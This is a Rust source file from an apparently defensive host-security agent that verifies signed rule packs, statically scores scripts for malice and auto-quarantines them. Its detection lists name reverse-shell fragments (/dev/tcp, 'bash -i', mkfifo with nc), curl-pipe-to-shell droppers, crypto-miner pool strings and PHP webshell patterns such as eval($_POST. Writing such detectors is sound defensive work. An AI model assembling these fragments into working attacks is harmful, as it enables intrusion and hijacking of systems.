use crate::quarantine::{
    list_quarantined_files, quarantine_file_verified_with_scan_root, QuarantineEntry,
    MAX_QUARANTINE_FILE_BYTES,
};
use crate::storage::SqliteStore;
use base64::Engine;
use chrono::{DateTime, Utc};
use sentinel_core::control_plane::{hex_encode, is_forbidden_forensic_file_path};
use sentinel_core::knowledge_pack::{
    builtin_knowledge_rules, glob_match_pattern, is_forbidden_quarantine_path,
    simhash_hamming_distance, validate_knowledge_rule, verify_knowledge_pack_ed25519,
    KnowledgePack, KnowledgeRule, SignedKnowledgePackEnvelope, DEFAULT_AUTO_QUARANTINE_THRESHOLD,
    KNOWLEDGE_PACK_SCHEMA_VERSION,
};
use sentinel_core::{evidence_value, upsert_evidence, Finding, SentinelConfig, SentinelResult};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::fs::{self, OpenOptions};
use std::io::Read;
use std::path::{Path, PathBuf};
use tracing::{debug, info, warn};

const KNOWLEDGE_PACK_LKG_RULE_ID: &str = "knowledge_pack_lkg";
const LOCAL_BRAIN_STATS_RULE_ID: &str = "local_brain_stats";
const RESTORED_TRUST_HASHES_RULE_ID: &str = "quarantine_restored_trust_hashes";
const LOCAL_BRAIN_STATUS_FILENAME: &str = "local-brain-status.json";

const MAX_DNA_HEAD_BYTES: usize = 256 * 1024;
const MAX_DNA_TAIL_BYTES: usize = 32 * 1024;
const MAX_CORPUS_BYTES: usize = 384 * 1024;
const MAX_BASE64_BLOBS_PER_PASS: usize = 64;
const MAX_BASE64_DECODED_BYTES: usize = 128 * 1024;
const MAX_RESTORED_TRUST_HASHES: usize = 256;
const NON_HUMAN_BENIGN_DNA_VETO_SCORE: u8 = 45;

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct PersistedKnowledgePackState {
    #[serde(default)]
    pub envelope: Option<SignedKnowledgePackEnvelope>,
    #[serde(default)]
    pub synced_at: Option<DateTime<Utc>>,
    #[serde(default)]
    pub last_error: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct LocalBrainStats {
    pub total_evaluated: u64,
    pub benign_suppressed: u64,
    pub malicious_quarantined: u64,
    pub malicious_escalated: u64,
    pub dna_analyzed_files: u64,
    #[serde(default)]
    pub last_evaluated_at: Option<DateTime<Utc>>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct LocalBrainStatusSnapshot {
    pub pack_version: u64,
    pub pack_label: String,
    pub pack_sha256: String,
    pub rules_count: usize,
    pub auto_quarantine_enabled: bool,
    pub auto_quarantine_threshold: u8,
    #[serde(default)]
    pub synced_at: Option<DateTime<Utc>>,
    #[serde(default)]
    pub last_error: String,
    pub stats: LocalBrainStats,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScriptDnaReport {
    pub path: String,
    pub sha256: String,
    pub simhash: String,
    pub size_bytes: u64,
    pub entropy_x100: u16,
    pub max_line_len: usize,
    pub deobfuscation_layers: u8,
    pub script_kind: String,
    pub sources: Vec<String>,
    pub sinks: Vec<String>,
    pub obfuscation_flags: Vec<String>,
    pub threat_markers: Vec<String>,
    pub malicious_score: u8,
    pub confidence_summary: String,
    #[serde(skip)]
    pub normalized_corpus: String,
}

#[derive(Debug, Clone, Default)]
pub struct LocalBrainEvaluationReport {
    pub evaluated_count: usize,
    pub benign_suppressed_count: usize,
    pub auto_quarantined_count: usize,
    pub escalated_count: usize,
    pub dna_analyzed_count: usize,
}

fn status_snapshot_path(config: &SentinelConfig) -> PathBuf {
    config
        .storage
        .path
        .parent()
        .map(|p| p.join(LOCAL_BRAIN_STATUS_FILENAME))
        .unwrap_or_else(|| PathBuf::from(LOCAL_BRAIN_STATUS_FILENAME))
}

pub fn load_lkg_knowledge_pack(
    store: &SqliteStore,
) -> SentinelResult<PersistedKnowledgePackState> {
    Ok(store
        .load_rule_state::<PersistedKnowledgePackState>(KNOWLEDGE_PACK_LKG_RULE_ID)?
        .unwrap_or_default())
}

pub fn load_local_brain_stats(store: &SqliteStore) -> SentinelResult<LocalBrainStats> {
    Ok(store
        .load_rule_state::<LocalBrainStats>(LOCAL_BRAIN_STATS_RULE_ID)?
        .unwrap_or_default())
}

pub fn load_restored_trust_hashes(store: &SqliteStore) -> BTreeMap<String, DateTime<Utc>> {
    store
        .load_rule_state::<BTreeMap<String, DateTime<Utc>>>(RESTORED_TRUST_HASHES_RULE_ID)
        .ok()
        .flatten()
        .unwrap_or_default()
}

pub fn record_restored_trust_hash(
    config: &SentinelConfig,
    store: Option<&SqliteStore>,
    sha256: &str,
) {
    let clean = sha256.trim().to_ascii_lowercase();
    if clean.len() != 64 {
        return;
    }
    let fallback_store;
    let store_ref = match store {
        Some(s) => s,
        None => match SqliteStore::open(&config.storage.path) {
            Ok(opened) => {
                fallback_store = opened;
                &fallback_store
            }
            Err(_) => return,
        },
    };
    let mut map = load_restored_trust_hashes(store_ref);
    map.insert(clean, Utc::now());
    while map.len() > MAX_RESTORED_TRUST_HASHES {
        if let Some(oldest_key) = map
            .iter()
            .min_by_key(|(_, ts)| *ts)
            .map(|(k, _)| k.clone())
        {
            map.remove(&oldest_key);
        } else {
            break;
        }
    }
    let _ = store_ref.save_rule_state(RESTORED_TRUST_HASHES_RULE_ID, &map);
}

/// Verify Ed25519 signature, anti-downgrade monotonic version, and node binding before atomically persisting LKG pack.
pub fn save_verified_knowledge_pack(
    config: &SentinelConfig,
    store: &SqliteStore,
    envelope: SignedKnowledgePackEnvelope,
    pinned_pub_hex: &str,
    expected_node_id: &str,
) -> Result<u64, String> {
    verify_knowledge_pack_ed25519(&envelope, pinned_pub_hex)?;
    if envelope.pack.pack_version == 0 {
        return Err("knowledge pack pack_version must be >= 1".to_string());
    }
    if !envelope.pack.target_node_id.trim().is_empty()
        && !expected_node_id.trim().is_empty()
        && envelope.pack.target_node_id.trim() != expected_node_id.trim()
    {
        return Err(format!(
            "knowledge pack target_node_id '{}' does not match local node '{}'",
            envelope.pack.target_node_id, expected_node_id
        ));
    }
    let existing_ver = load_lkg_knowledge_pack(store)
        .ok()
        .and_then(|s| s.envelope.map(|e| e.pack.pack_version))
        .unwrap_or(0);
    if envelope.pack.pack_version < existing_ver {
        return Err(format!(
            "anti-downgrade policy rejected knowledge pack v{} < current LKG v{}",
            envelope.pack.pack_version, existing_ver
        ));
    }
    let version = envelope.pack.pack_version;
    let state = PersistedKnowledgePackState {
        envelope: Some(envelope),
        synced_at: Some(Utc::now()),
        last_error: String::new(),
    };
    store
        .save_rule_state(KNOWLEDGE_PACK_LKG_RULE_ID, &state)
        .map_err(|e| format!("failed to persist knowledge pack LKG: {e}"))?;
    let stats = load_local_brain_stats(store).unwrap_or_default();
    write_status_snapshot(config, &state, &stats);
    Ok(version)
}

pub fn touch_knowledge_pack_sync(
    config: &SentinelConfig,
    store: &SqliteStore,
    last_error: Option<&str>,
) {
    let mut state = load_lkg_knowledge_pack(store).unwrap_or_default();
    let error_changed = match last_error {
        Some(err) => {
            let changed = state.last_error != err;
            state.last_error = err.to_string();
            changed
        }
        None => {
            let changed = !state.last_error.is_empty();
            state.synced_at = Some(Utc::now());
            state.last_error.clear();
            changed
        }
    };
    // Avoid rewriting the full signed knowledge pack in SQLite on every unchanged 60s poll;
    // persist to SQLite only when error state transitions, while keeping the small status file fresh.
    if error_changed {
        let _ = store.save_rule_state(KNOWLEDGE_PACK_LKG_RULE_ID, &state);
    }
    let stats = load_local_brain_stats(store).unwrap_or_default();
    write_status_snapshot(config, &state, &stats);
}

/// When a verified signed Knowledge Pack is present from Panel, it is authoritative (so disabling a built-in
/// rule in Panel actually disables it on the Agent!). Only fall back to hardcoded built-in rules when offline/never synced.
fn effective_pack_from_state(state: &PersistedKnowledgePackState) -> KnowledgePack {
    if let Some(env) = &state.envelope {
        let valid_rules: Vec<KnowledgeRule> = env
            .pack
            .rules
            .iter()
            .filter(|r| validate_knowledge_rule(r).is_ok())
            .cloned()
            .collect();
        return KnowledgePack {
            schema_version: env.pack.schema_version,
            pack_version: env.pack.pack_version,
            pack_label: env.pack.pack_label.clone(),
            issued_at: env.pack.issued_at.clone(),
            target_node_id: env.pack.target_node_id.clone(),
            auto_quarantine_enabled: env.pack.auto_quarantine_enabled,
            auto_quarantine_threshold: env.pack.auto_quarantine_threshold.clamp(90, 100),
            rules: valid_rules,
        };
    }
    KnowledgePack {
        schema_version: KNOWLEDGE_PACK_SCHEMA_VERSION,
        pack_version: 0,
        pack_label: "builtin-v0.9.1".to_string(),
        issued_at: "2026-12-22T00:00:00Z".to_string(),
        target_node_id: String::new(),
        auto_quarantine_enabled: true,
        auto_quarantine_threshold: DEFAULT_AUTO_QUARANTINE_THRESHOLD,
        rules: builtin_knowledge_rules(),
    }
}

fn write_status_snapshot(
    config: &SentinelConfig,
    state: &PersistedKnowledgePackState,
    stats: &LocalBrainStats,
) {
    let effective = effective_pack_from_state(state);
    let active_rules = effective.rules.iter().filter(|r| r.enabled).count();
    let snap = LocalBrainStatusSnapshot {
        pack_version: effective.pack_version,
        pack_label: effective.pack_label,
        pack_sha256: state
            .envelope
            .as_ref()
            .map(|e| e.sha256.clone())
            .unwrap_or_default(),
        rules_count: active_rules,
        auto_quarantine_enabled: effective.auto_quarantine_enabled,
        auto_quarantine_threshold: effective.auto_quarantine_threshold,
        synced_at: state.synced_at,
        last_error: state.last_error.clone(),
        stats: stats.clone(),
    };
    let path = status_snapshot_path(config);
    if let Some(parent) = path.parent() {
        let _ = fs::create_dir_all(parent);
    }
    if let Ok(serialized) = serde_json::to_string_pretty(&snap) {
        let _ = fs::write(&path, serialized);
    }
}

/// Lightweight heartbeat snapshot of local brain state (never requires SQLite handle).
pub fn collect_local_brain_status_json(config: &SentinelConfig) -> Value {
    let path = status_snapshot_path(config);
    let snap = fs::read_to_string(&path)
        .ok()
        .and_then(|raw| serde_json::from_str::<LocalBrainStatusSnapshot>(&raw).ok())
        .unwrap_or_else(|| {
            let builtin = builtin_knowledge_rules();
            LocalBrainStatusSnapshot {
                pack_version: 0,
                pack_label: "builtin-v0.9.1".to_string(),
                pack_sha256: String::new(),
                rules_count: builtin.iter().filter(|r| r.enabled).count(),
                auto_quarantine_enabled: true,
                auto_quarantine_threshold: DEFAULT_AUTO_QUARANTINE_THRESHOLD,
                synced_at: None,
                last_error: String::new(),
                stats: LocalBrainStats::default(),
            }
        });
    serde_json::to_value(snap).unwrap_or_else(|_| json!({}))
}

/// Lightweight heartbeat snapshot of Agent quarantine vault entries (active quarantined entries sorted first!).
pub fn collect_quarantine_summary_json(config: &SentinelConfig) -> Value {
    let mut entries: Vec<QuarantineEntry> = list_quarantined_files(config).unwrap_or_default();
    let active_count = entries.iter().filter(|e| e.status == "quarantined").count();
    let restored_count = entries.iter().filter(|e| e.status == "restored").count();
    entries.sort_by_key(|e| (e.status != "quarantined", std::cmp::Reverse(e.quarantined_at)));
    let items: Vec<Value> = entries
        .into_iter()
        .take(30)
        .map(|e| {
            json!({
                "id": e.id,
                "original_path": e.original_path,
                "sha256": e.sha256,
                "size_bytes": e.size_bytes,
                "original_mode_octal": e.original_mode_octal,
                "reason": e.reason,
                "rule_id": e.rule_id,
                "status": e.status,
                "quarantined_at": e.quarantined_at,
                "restored_at": e.restored_at,
            })
        })
        .collect();
    json!({
        "active_count": active_count,
        "restored_count": restored_count,
        "entries": items,
    })
}

fn is_script_extension(path_str: &str) -> bool {
    let lower = path_str.to_ascii_lowercase();
    [
        ".php", ".phtml", ".php5", ".php7", ".phar", ".jsp", ".jspx", ".sh", ".bash", ".py",
        ".pl", ".rb", ".cgi", "bashrc",
    ]
    .iter()
    .any(|ext| lower.ends_with(ext))
}

fn truncate_utf8_safe(s: &mut String, max_bytes: usize) {
    if s.len() <= max_bytes {
        return;
    }
    let mut cut = max_bytes;
    while cut > 0 && !s.is_char_boundary(cut) {
        cut -= 1;
    }
    s.truncate(cut);
}

/// Pure-static Script DNA analysis:
/// - Opens with O_NOFOLLOW on Unix (zero symlink TOCTOU).
/// - Stream-computes full-file SHA-256 (up to 16 MiB, matching quarantine SHA-256 so restored files never loop!).
/// - Analyzes first 256 KiB + last 32 KiB (catches tail-appended WebShell payloads!).
/// - Handles PNG/JPEG polyglot WebShells on script extensions AND computes full SHA-256 on ELF binaries for `ioc_hash` matching.
pub fn analyze_script_dna(path: &Path) -> Option<ScriptDnaReport> {
    let path_str = path.to_string_lossy().replace('\\', "/");
    if is_forbidden_forensic_file_path(&path_str) {
        return None;
    }
    let meta = fs::symlink_metadata(path).ok()?;
    if meta.file_type().is_symlink() || !meta.is_file() {
        return None;
    }
    let mut opts = OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.custom_flags(libc::O_NOFOLLOW);
    }
    let mut file = opts.open(path).ok()?;
    let fd_meta = file.metadata().ok()?;
    if !fd_meta.is_file() {
        return None;
    }
    let size_bytes = fd_meta.len();
    if size_bytes == 0 || size_bytes > MAX_QUARANTINE_FILE_BYTES {
        return None;
    }

    let mut hasher = Sha256::new();
    let mut head_buf = Vec::with_capacity(size_bytes.min(MAX_DNA_HEAD_BYTES as u64) as usize);
    let mut tail_ring = Vec::<u8>::new();
    let mut chunk = [0u8; 32 * 1024];
    let mut total_read: u64 = 0;

    loop {
        let n = file.read(&mut chunk).ok()?;
        if n == 0 {
            break;
        }
        total_read = total_read.saturating_add(n as u64);
        if total_read > MAX_QUARANTINE_FILE_BYTES {
            return None;
        }
        hasher.update(&chunk[..n]);
        if head_buf.len() < MAX_DNA_HEAD_BYTES {
            let take = (MAX_DNA_HEAD_BYTES - head_buf.len()).min(n);
            head_buf.extend_from_slice(&chunk[..take]);
        }
        if total_read > MAX_DNA_HEAD_BYTES as u64 {
            if n >= MAX_DNA_TAIL_BYTES {
                tail_ring.clear();
                tail_ring.extend_from_slice(&chunk[n - MAX_DNA_TAIL_BYTES..n]);
            } else {
                tail_ring.extend_from_slice(&chunk[..n]);
                if tail_ring.len() > MAX_DNA_TAIL_BYTES {
                    let drop_n = tail_ring.len() - MAX_DNA_TAIL_BYTES;
                    tail_ring.drain(0..drop_n);
                }
            }
        }
    }
    if head_buf.is_empty() {
        return None;
    }
    let sha256 = hex_encode(&hasher.finalize());

    let looks_binary_header = head_buf.starts_with(b"\x7fELF")
        || head_buf.starts_with(b"\x89PNG")
        || head_buf.starts_with(b"\xff\xd8\xff")
        || head_buf.starts_with(b"PK\x03\x04")
        || head_buf.starts_with(b"\x1f\x8b\x08");
    let is_elf = head_buf.starts_with(b"\x7fELF");

    // For pure binary non-script payloads (e.g., ELF crypto-miners or real PNGs), return hash-only DNA
    // so exact `ioc_hash` rules still work, while NEVER skipping `.php`/`.jsp`/`.sh`/`.py` polyglots!
    if is_elf || (looks_binary_header && !is_script_extension(&path_str)) {
        return Some(ScriptDnaReport {
            path: path_str,
            sha256,
            simhash: String::new(),
            size_bytes: total_read,
            entropy_x100: shannon_entropy_x100(&head_buf),
            max_line_len: 0,
            deobfuscation_layers: 0,
            script_kind: if is_elf { "elf".to_string() } else { "binary".to_string() },
            sources: Vec::new(),
            sinks: Vec::new(),
            obfuscation_flags: Vec::new(),
            threat_markers: Vec::new(),
            malicious_score: 0,
            confidence_summary: "二进制文件已计算完整 SHA-256 指纹（用于精确哈希 IOC 匹配）".to_string(),
            normalized_corpus: String::new(),
        });
    }

    let mut text = String::from_utf8_lossy(&head_buf).to_string();
    if !tail_ring.is_empty() {
        text.push('\n');
        text.push_str(&String::from_utf8_lossy(&tail_ring));
    }
    Some(analyze_script_dna_from_text(
        &path_str,
        &sha256,
        total_read,
        &text,
    ))
}

pub fn analyze_script_dna_from_text(
    path_str: &str,
    sha256: &str,
    size_bytes: u64,
    text: &str,
) -> ScriptDnaReport {
    let entropy_x100 = shannon_entropy_x100(text.as_bytes());
    let max_line_len = text.lines().map(str::len).max().unwrap_or(0);
    let lower_original = text.to_ascii_lowercase();
    let script_kind = detect_script_kind(path_str, &lower_original);

    // 3-layer pure static de-obfuscation
    let mut deobfuscation_layers: u8 = 0;
    let mut decoded_chunks: Vec<String> = Vec::new();
    let mut obfuscation_flags: Vec<String> = Vec::new();

    if let Some(unescaped) = decode_hex_and_chr_escapes(text) {
        if !unescaped.is_empty() {
            deobfuscation_layers = deobfuscation_layers.saturating_add(1);
            obfuscation_flags.push("hex_or_chr_escape".to_string());
            decoded_chunks.push(unescaped.to_ascii_lowercase());
        }
    }

    let pass1_b64 = extract_and_decode_base64_blobs(text);
    if !pass1_b64.is_empty() {
        deobfuscation_layers = deobfuscation_layers.saturating_add(1);
        let joined1 = pass1_b64.join("\n");
        let pass2_b64 = extract_and_decode_base64_blobs(&joined1);
        decoded_chunks.push(joined1.to_ascii_lowercase());
        if !pass2_b64.is_empty() {
            deobfuscation_layers = deobfuscation_layers.saturating_add(1);
            obfuscation_flags.push("multi_layer_base64".to_string());
            decoded_chunks.push(pass2_b64.join("\n").to_ascii_lowercase());
        }
    }

    let decoded_only = decoded_chunks.join("\n");
    let mut normalized_corpus = lower_original.clone();
    if !decoded_only.is_empty() {
        normalized_corpus.push('\n');
        normalized_corpus.push_str(&decoded_only);
    }
    truncate_utf8_safe(&mut normalized_corpus, MAX_CORPUS_BYTES);

    let simhash = compute_script_simhash(&normalized_corpus);

    // Detect obfuscation markers
    for (needle, flag) in [
        ("base64_decode", "base64_decode"),
        ("gzinflate", "gzinflate"),
        ("gzuncompress", "gzuncompress"),
        ("str_rot13", "str_rot13"),
        ("openssl_decrypt", "openssl_decrypt"),
        ("fromcharcode", "from_char_code"),
        ("base64 -d", "shell_base64_decode"),
        ("base64 --decode", "shell_base64_decode"),
    ] {
        if normalized_corpus.contains(needle) && !obfuscation_flags.iter().any(|f| f == flag) {
            obfuscation_flags.push(flag.to_string());
        }
    }
    if entropy_x100 >= 560 && size_bytes >= 256 {
        obfuscation_flags.push("high_entropy".to_string());
    }
    if max_line_len >= 1200 {
        obfuscation_flags.push("ultra_long_line".to_string());
    }

    // Detect untrusted input sources
    let mut sources = Vec::new();
    for (needle, label) in [
        ("$_post", "$_POST"),
        ("$_get", "$_GET"),
        ("$_request", "$_REQUEST"),
        ("$_cookie", "$_COOKIE"),
        ("php://input", "php://input"),
        ("request.getparameter", "request.getParameter"),
        ("http_user_agent", "HTTP_USER_AGENT"),
    ] {
        if normalized_corpus.contains(needle) {
            sources.push(label.to_string());
        }
    }

    // Detect dangerous execution sinks
    let mut sinks = Vec::new();
    for (needle, label) in [
        ("eval(", "eval"),
        ("@eval(", "eval"),
        ("assert(", "assert"),
        ("@assert(", "assert"),
        ("system(", "system"),
        ("passthru(", "passthru"),
        ("shell_exec(", "shell_exec"),
        ("proc_open(", "proc_open"),
        ("popen(", "popen"),
        ("create_function(", "create_function"),
        ("call_user_func(", "call_user_func"),
        ("runtime.getruntime().exec", "Runtime.exec"),
        ("pty.spawn", "pty.spawn"),
    ] {
        if normalized_corpus.contains(needle) && !sinks.iter().any(|s| s == label) {
            sinks.push(label.to_string());
        }
    }

    // Detect concrete high-signal malware / backdoor / miner markers
    let mut threat_markers = Vec::new();
    let compact_corpus: String = normalized_corpus
        .chars()
        .filter(|c| !c.is_ascii_whitespace())
        .collect();

    let contains_any = |hay: &str, needles: &[String]| needles.iter().any(|n| hay.contains(n.as_str()));

    if normalized_corpus.contains(sentinel_core::ioc!("/dev/tcp/").as_str())
        && contains_any(
            &normalized_corpus,
            &[
                sentinel_core::ioc!("bash -i"),
                sentinel_core::ioc!("sh -i"),
                sentinel_core::ioc!("0>&1"),
                sentinel_core::ioc!(">&/dev/tcp/"),
                sentinel_core::ioc!(">& /dev/tcp/"),
            ],
        )
    {
        threat_markers.push("dev_tcp_revshell".to_string());
    }
    if normalized_corpus.contains(sentinel_core::ioc!("socket.socket").as_str())
        && normalized_corpus.contains(sentinel_core::ioc!("os.dup2").as_str())
        && contains_any(
            &normalized_corpus,
            &[
                sentinel_core::ioc!("pty.spawn"),
                sentinel_core::ioc!("/bin/sh"),
                sentinel_core::ioc!("/bin/bash"),
            ],
        )
    {
        threat_markers.push("python_pty_revshell".to_string());
    }
    if normalized_corpus.contains(sentinel_core::ioc!("mkfifo").as_str())
        && contains_any(
            &normalized_corpus,
            &[
                sentinel_core::ioc!("/bin/sh"),
                sentinel_core::ioc!("/bin/bash"),
                sentinel_core::ioc!("nc "),
                sentinel_core::ioc!("ncat "),
            ],
        )
    {
        threat_markers.push("nc_mkfifo_revshell".to_string());
    }
    if (normalized_corpus.contains("curl ") || normalized_corpus.contains("wget "))
        && contains_any(
            &normalized_corpus,
            &[
                sentinel_core::ioc!("| sh"),
                sentinel_core::ioc!("| bash"),
                sentinel_core::ioc!("|sh"),
                sentinel_core::ioc!("|bash"),
            ],
        )
        && (path_str.starts_with("/tmp/")
            || path_str.starts_with("/dev/shm/")
            || normalized_corpus.contains(sentinel_core::ioc!("chmod +x").as_str())
            || normalized_corpus.contains(sentinel_core::ioc!("base64 -d").as_str()))
    {
        threat_markers.push("remote_pipe_dropper".to_string());
    }
    if contains_any(
        &normalized_corpus,
        &[
            sentinel_core::ioc!("stratum+tcp://"),
            sentinel_core::ioc!("stratum+ssl://"),
        ],
    ) && contains_any(
        &normalized_corpus,
        &[
            sentinel_core::ioc!("xmrig"),
            sentinel_core::ioc!("--donate-level"),
            sentinel_core::ioc!("cryptonight"),
            sentinel_core::ioc!("randomx"),
        ],
    ) {
        threat_markers.push("crypto_miner_pool".to_string());
    }
    if contains_any(
        &normalized_corpus,
        &[
            sentinel_core::ioc!("kdevtmpfsi"),
            sentinel_core::ioc!("kinsing"),
            sentinel_core::ioc!("c3pool.com"),
        ],
    ) {
        threat_markers.push("known_miner_family".to_string());
    }
    if contains_any(
        &compact_corpus,
        &[
            sentinel_core::ioc!("eval($_post"),
            sentinel_core::ioc!("eval($_request"),
            sentinel_core::ioc!("eval($_get"),
            sentinel_core::ioc!("eval($_cookie"),
            sentinel_core::ioc!("assert($_post"),
            sentinel_core::ioc!("assert($_request"),
            sentinel_core::ioc!("eval(base64_decode("),
            sentinel_core::ioc!("eval(gzinflate("),
            sentinel_core::ioc!("eval(openssl_decrypt("),
            sentinel_core::ioc!("system($_post"),
            sentinel_core::ioc!("system($_get"),
            sentinel_core::ioc!("system($_request"),
            sentinel_core::ioc!("passthru($_post"),
            sentinel_core::ioc!("shell_exec($_post"),
            sentinel_core::ioc!("shell_exec($_get"),
        ],
    ) {
        threat_markers.push("direct_webshell_exec".to_string());
    }
    if normalized_corpus.contains(sentinel_core::ioc!("ld_preload").as_str())
        && (normalized_corpus.contains("/tmp/") || normalized_corpus.contains("/dev/shm/"))
    {
        threat_markers.push("ld_preload_tmp_hijack".to_string());
    }

    // Check if static de-obfuscation revealed ANY dangerous sink/marker that was NOT present in raw plaintext.
    let hidden_sink_markers = [
        sentinel_core::ioc!("eval("),
        sentinel_core::ioc!("system("),
        sentinel_core::ioc!("shell_exec("),
        sentinel_core::ioc!("passthru("),
        sentinel_core::ioc!("/dev/tcp/"),
        sentinel_core::ioc!("pty.spawn"),
        sentinel_core::ioc!("stratum+tcp://"),
    ];
    let hidden_payload_revealed = !decoded_only.is_empty()
        && hidden_sink_markers
            .iter()
            .any(|m| decoded_only.contains(m.as_str()) && !lower_original.contains(m.as_str()));

    // Compute calibrated 0..=100 malicious score.
    let mut score: i32 = 0;

    if threat_markers.iter().any(|m| {
        matches!(
            m.as_str(),
            "dev_tcp_revshell"
                | "python_pty_revshell"
                | "nc_mkfifo_revshell"
                | "crypto_miner_pool"
                | "known_miner_family"
        )
    }) {
        score = score.max(98);
    }
    if threat_markers.iter().any(|m| m == "direct_webshell_exec") {
        score = score.max(97);
    }
    if threat_markers.iter().any(|m| m == "remote_pipe_dropper") {
        score = score.max(96);
    }
    if threat_markers.iter().any(|m| m == "ld_preload_tmp_hijack") {
        score = score.max(94);
    }

    let has_source = !sources.is_empty();
    let has_strong_sink = sinks.iter().any(|s| {
        matches!(
            s.as_str(),
            "eval"
                | "assert"
                | "system"
                | "passthru"
                | "shell_exec"
                | "proc_open"
                | "popen"
                | "create_function"
                | "Runtime.exec"
        )
    });
    let has_obfuscation = obfuscation_flags.iter().any(|f| {
        matches!(
            f.as_str(),
            "base64_decode"
                | "gzinflate"
                | "gzuncompress"
                | "str_rot13"
                | "openssl_decrypt"
                | "hex_or_chr_escape"
                | "multi_layer_base64"
        )
    });

    if has_source && has_strong_sink && has_obfuscation {
        score = score.max(96);
    } else if has_source && has_strong_sink {
        score = score.max(82);
    } else if has_strong_sink && has_obfuscation && (entropy_x100 >= 530 || deobfuscation_layers >= 1)
    {
        score = score.max(85);
    } else if has_strong_sink {
        score = score.max(35);
    } else if has_obfuscation {
        // Obfuscation / base64_decode alone WITHOUT exec sink (e.g. favicon upload, TwoNav) stays low!
        score = score.max(15);
    }

    if hidden_payload_revealed {
        score = (score + 35).min(99);
        if !threat_markers.iter().any(|m| m == "hidden_deobfuscated_payload") {
            threat_markers.push("hidden_deobfuscated_payload".to_string());
        }
    }

    if (path_str.starts_with("/tmp/") || path_str.starts_with("/dev/shm/"))
        && (has_strong_sink || !threat_markers.is_empty())
    {
        score = (score + 8).min(99);
    }

    let malicious_score = score.clamp(0, 100) as u8;
    let confidence_summary = if malicious_score >= 95 {
        format!(
            "本地脚本 DNA 引擎高确定性判定为恶意 ({malicious_score}%)：命中特征 [{}]",
            if threat_markers.is_empty() {
                format!("sources={:?} -> sinks={:?} + obfuscation", sources, sinks)
            } else {
                threat_markers.join(", ")
            }
        )
    } else if malicious_score >= 60 {
        format!(
            "本地脚本 DNA 引擎判定为可疑 ({malicious_score}%)：输入源 {:?}，执行点 {:?}，混淆标记 {:?}",
            sources, sinks, obfuscation_flags
        )
    } else {
        format!(
            "本地脚本 DNA 引擎未发现高危恶意特征（得分 {malicious_score}%，熵值 {:.2}）",
            f64::from(entropy_x100) / 100.0
        )
    };

    ScriptDnaReport {
        path: path_str.to_string(),
        sha256: sha256.to_string(),
        simhash,
        size_bytes,
        entropy_x100,
        max_line_len,
        deobfuscation_layers,
        script_kind,
        sources,
        sinks,
        obfuscation_flags,
        threat_markers,
        malicious_score,
        confidence_summary,
        normalized_corpus,
    }
}

/// Evaluate scan findings locally with zero external LLM calls:
/// 1) Runs static Script DNA on file-backed findings.
/// 2) Evaluates active Knowledge Pack rules in strict priority order (human_locked=100 > builtin=80 > remote_feed=78 > ai_distilled=75).
/// 3) Suppresses verified benign noise (>= 90%, never CHAIN-001, and never overrides malicious DNA unless human_locked).
/// 4) Losslessly auto-quarantines >= threshold (default 95%) malicious scripts outside protected OS directories.
pub fn evaluate_findings_with_local_brain(
    findings: &mut Vec<Finding>,
    config: &SentinelConfig,
    store: Option<&SqliteStore>,
    scan_root: &Path,
    allow_auto_quarantine: bool,
) -> LocalBrainEvaluationReport {
    let mut eval_report = LocalBrainEvaluationReport::default();
    if findings.is_empty() {
        return eval_report;
    }

    let persisted = store
        .and_then(|s| load_lkg_knowledge_pack(s).ok())
        .unwrap_or_default();
    let pack = effective_pack_from_state(&persisted);
    let node_id = store
        .and_then(|s| crate::panel::load_v2_credentials(config, s).ok().flatten())
        .map(|c| c.node_id)
        .unwrap_or_default();
    let restored_trust = store
        .map(load_restored_trust_hashes)
        .unwrap_or_default();
    let synced_malware_hashes = crate::threat_intel::load_synced_malware_hash_map(store);

    let mut active_rules: Vec<&KnowledgeRule> = pack
        .rules
        .iter()
        .filter(|r| {
            r.enabled
                && (r.scope_node_id.trim().is_empty()
                    || (!node_id.is_empty() && r.scope_node_id == node_id))
        })
        .collect();
    active_rules.sort_by(|a, b| {
        b.priority
            .cmp(&a.priority)
            .then_with(|| b.override_lock.cmp(&a.override_lock))
            .then_with(|| b.confidence.cmp(&a.confidence))
            .then_with(|| a.id.cmp(&b.id))
    });

    let mut dna_cache: HashMap<PathBuf, Option<ScriptDnaReport>> = HashMap::new();
    let mut quarantined_in_scan: HashMap<PathBuf, QuarantineEntry> = HashMap::new();
    let mut retained = Vec::with_capacity(findings.len());
    let mut stats = store
        .and_then(|s| load_local_brain_stats(s).ok())
        .unwrap_or_default();

    for mut finding in findings.drain(..) {
        eval_report.evaluated_count += 1;
        stats.total_evaluated = stats.total_evaluated.saturating_add(1);

        let candidate_path = extract_candidate_file_path(&finding, scan_root);
        let resolved_path = candidate_path.as_deref().map(|raw| {
            if scan_root == Path::new("/") {
                PathBuf::from(raw)
            } else {
                crate::utils::fs::resolve_under_root(scan_root, Path::new(raw))
            }
        });

        let dna = if let Some(ref p) = resolved_path {
            if let Some(cached) = dna_cache.get(p) {
                cached.clone()
            } else {
                let res = analyze_script_dna(p);
                if res.is_some() {
                    eval_report.dna_analyzed_count += 1;
                    stats.dna_analyzed_files = stats.dna_analyzed_files.saturating_add(1);
                }
                dna_cache.insert(p.clone(), res.clone());
                res
            }
        } else {
            None
        };

        if let Some(ref report) = dna {
            upsert_evidence(&mut finding.evidence, "script_dna_sha256", &report.sha256);
            if !report.simhash.is_empty() {
                upsert_evidence(&mut finding.evidence, "script_dna_simhash", &report.simhash);
            }
            upsert_evidence(
                &mut finding.evidence,
                "script_dna_entropy",
                format!("{:.2}", f64::from(report.entropy_x100) / 100.0),
            );
            upsert_evidence(
                &mut finding.evidence,
                "script_dna_score",
                report.malicious_score.to_string(),
            );
            if !report.threat_markers.is_empty() {
                upsert_evidence(
                    &mut finding.evidence,
                    "script_dna_markers",
                    report.threat_markers.join(", "),
                );
            }
        }

        // Evaluate sorted knowledge rules
        let mut matched_rule: Option<&KnowledgeRule> = None;
        for rule in &active_rules {
            if !rule_matches_finding(rule, &finding, candidate_path.as_deref(), dna.as_ref()) {
                continue;
            }
